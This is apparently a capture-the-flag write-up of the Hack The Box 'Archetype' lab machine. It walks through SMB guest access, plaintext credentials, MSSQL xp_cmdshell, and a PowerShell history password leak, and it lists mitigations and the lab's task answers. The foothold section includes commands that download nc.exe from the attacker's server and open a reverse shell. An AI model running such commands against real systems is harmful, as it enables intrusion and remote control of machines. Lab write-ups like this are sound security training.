---
title: Archetype
tags:
  - Windows
  - Very Easy
  - Starting Point
date: 2026-12-13
techniques: SMB guest · Credentials in .dtsConfig · MSSQL xp_cmdshell · PowerShell history · psexec
video: video.mp4
poster: poster.jpg
---

# Archetype — Hack The Box (Starting Point Tier 2)

## Summary
Archetype is a Windows Server 2019 machine running SMB and Microsoft SQL Server. A share open to guest users holds a backup config file with SQL credentials in plain text. Those credentials give `sysadmin` on MSSQL, which lets us run OS commands through `xp_cmdshell`. For privilege escalation, the PowerShell history of the service account contains the local administrator password, also in plain text.

**Main weakness:** secrets forgotten in plain text (a config backup on an open share, and a PowerShell history file).

## Concepts & tools
- Port and service enumeration with `nmap`
- SMB enumeration as guest with `smbmap` and `smbclient`
- Reading an SSIS config file (`.dtsConfig`) with a connection string
- MSSQL access with Impacket `mssqlclient` (Windows authentication)
- Command execution on MSSQL with `xp_cmdshell`
- Reverse shell with `nc.exe` served over a Python HTTP server
- Credential hunting in the PowerShell history (`ConsoleHost_history.txt`, PSReadLine)
- Remote SYSTEM shell with Impacket `psexec`

## 1. Enumeration

### Nmap
First, a scan to see which services are exposed.

```bash
nmap -sC -sV <TARGET_IP>
```

Relevant results:

| Port | Service |
|------|---------|
| 135, 139, 445 | MSRPC / SMB (guest allowed, message signing not required) |
| 1433 | Microsoft SQL Server 2017 (14.00.1000) |
| 5985 | WinRM |
| 47001 + high RPC ports | WinRM / RPC |

SMB and MSSQL on a Windows host is a classic combination: SMB may leak files, and MSSQL may let us execute code if we get credentials.

### SMB as guest
Nmap said guest access is allowed, so I listed the shares without a password.

```bash
smbmap -H <TARGET_IP> -u guest
```

```
ADMIN$     NO ACCESS
backups    READ ONLY
C$         NO ACCESS
IPC$       READ ONLY
```

`backups` is the only non-default share and it is readable. That is the obvious place to look.

> Small mistake: my first try failed because I typed the IP starting with `192.` instead of `10.`. Always copy the target IP from the HTB panel.

### Downloading the backup
```bash
smbclient -N //<TARGET_IP>/backups
smb: \> ls
smb: \> get prod.dtsConfig
```

`prod.dtsConfig` is an SSIS (SQL Server Integration Services) configuration file. It contains a connection string with the credentials in plain text:

```xml
... Password=<REDACTED>;User ID=ARCHETYPE\sql_svc; ...
```

So we have a domain-style account (`ARCHETYPE\sql_svc`) used by the SQL service.

## 2. Foothold / Exploitation

### Logging in to MSSQL
Because the account is a Windows account (`ARCHETYPE\...`), we need Windows authentication, not SQL authentication.

```bash
impacket-mssqlclient ARCHETYPE/sql_svc@<TARGET_IP> -windows-auth
```

Check our role on the server:

```sql
SELECT IS_SRVROLEMEMBER('sysadmin');
-- 1
```

`1` means `sql_svc` is `sysadmin`. A sysadmin can enable `xp_cmdshell`, a stored procedure that runs operating system commands.

### Command execution with xp_cmdshell
```sql
enable_xp_cmdshell
xp_cmdshell whoami
-- archetype\sql_svc
```

We can now run commands on Windows as `sql_svc`. Running everything through `xp_cmdshell` is slow, so the next step is a proper reverse shell.

### Reverse shell
On my machine, serve `nc.exe` and start a listener:

```bash
python3 -m http.server 80        # in the folder with nc.exe
nc -lvnp 443
```

From MSSQL, download `nc.exe` to a folder where `sql_svc` can write, and connect back:

```sql
xp_cmdshell "powershell -c cd C:\Users\sql_svc\Downloads; wget http://<TUN0_IP>/nc.exe -outfile nc.exe"
xp_cmdshell "powershell -c cd C:\Users\sql_svc\Downloads; .\nc.exe -e cmd.exe <TUN0_IP> 443"
```

The listener receives a `cmd.exe` shell as `archetype\sql_svc`.

### User flag
```
C:\Users\sql_svc\Desktop\user.txt  ->  <REDACTED>
```

## 3. Privilege Escalation
The HTB task suggests `winPEAS` for local enumeration. A common place to find secrets on Windows is the PowerShell history, which PSReadLine saves per user:

```
C:\Users\sql_svc\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

```cmd
type C:\Users\sql_svc\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

```
net.exe use T: \\Archetype\backups /user:administrator <REDACTED>
```

Someone mapped the `backups` share and typed the administrator password directly on the command line, so it was saved in the history.

### SYSTEM shell with psexec
With admin credentials and SMB open, `psexec` gives a shell as `NT AUTHORITY\SYSTEM`:

```bash
impacket-psexec administrator@<TARGET_IP>
```

```
C:\Users\Administrator\Desktop\root.txt  ->  <REDACTED>
```

## HTB task answers
| Task | Answer |
|------|--------|
| Non-administrative share | `backups` |
| Password in the config file | `<REDACTED>` |
| Impacket script to connect to MSSQL | `mssqlclient.py` |
| Script to search privilege escalation paths on Windows | `winPEAS` |
| File with the administrator password | `ConsoleHost_history.txt` |

## Lessons learned
- The whole machine falls because of **secrets left in plain text**: a config backup on a share open to guests, and a password typed on the command line and saved in the PowerShell history.
- A SQL service account with `sysadmin` is equivalent to code execution on the host (`xp_cmdshell`). Service accounts should have the minimum privileges they need.
- After getting a shell, check the PowerShell history early: it is quick and often has credentials.
- Double-check the target IP before thinking a tool is broken.

## Mitigations
- Disable guest/anonymous access to SMB and enable SMB signing.
- Never store credentials in config files on shares; use a secrets vault or Windows integrated authentication.
- Run SQL Server with a low-privilege account and do not give it `sysadmin`.
- Keep `xp_cmdshell` disabled.
- Do not pass passwords as command-line arguments; clear and protect PowerShell history files.
